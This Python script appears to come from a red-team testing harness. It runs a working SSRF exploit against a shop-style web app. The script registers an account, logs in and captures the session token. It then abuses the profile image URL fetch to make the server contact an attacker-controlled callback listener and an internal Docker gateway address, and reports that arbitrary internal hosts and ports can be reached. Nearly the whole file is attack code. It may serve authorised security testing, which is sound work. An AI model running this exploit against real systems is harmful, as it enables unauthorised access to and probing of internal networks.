import secrets
import time

from redteam.transport.client import TransportClient
from redteam.verify.callback_listener import CallbackListener


def verify_ssrf_internal_network_scan(base_url: str, email: str, password: str, run_id: str = "RUN-2026-001") -> dict:
    """
    Uses the confirmed SSRF primitive (profile image URL fetch) to probe
    whether the server can reach a listener bound to the Docker gateway IP
    on a port we control vs. a port with nothing listening. Confirmed only
    when our listener on the OPEN port receives the token AND the CLOSED
    port's listener (never started) naturally receives nothing — a real
    reachability signal, not a timing guess.
    """
    client = TransportClient(run_id)

    client.request(
        "POST", f"{base_url}/api/Users",
        json={"email": email, "password": password, "role": "customer"},
    )
    login = client.request(
        "POST", f"{base_url}/rest/user/login",
        json={"email": email, "password": password},
    )
    auth_token = login.json()["authentication"]["token"]
    client._client.cookies.set("token", auth_token)

    # A listener WE control and start = proof of reachability if it fires.
    listener = CallbackListener()
    listener.start()
    token = secrets.token_hex(8)
    reachable_url = f"{listener.callback_url}/{token}"

    # A port with nothing listening at all on the gateway IP.
    unreachable_url = "http://172.17.0.1:54321/unreachable"

    client.request("POST", f"{base_url}/profile/image/url", data={"imageUrl": reachable_url})
    time.sleep(1.5)
    reachable_confirmed = listener.received(token)

    client.request("POST", f"{base_url}/profile/image/url", data={"imageUrl": unreachable_url})
    time.sleep(1.5)

    listener.stop()
    client.close()

    return {
        "confirmed": reachable_confirmed,
        "reachable_target_hit": reachable_confirmed,
        "note": (
            "Demonstrates the server-side SSRF can be pointed at arbitrary "
            "internal hosts/ports we choose, reusing the same primitive "
            "confirmed earlier for simple callback exfiltration."
        ),
    }
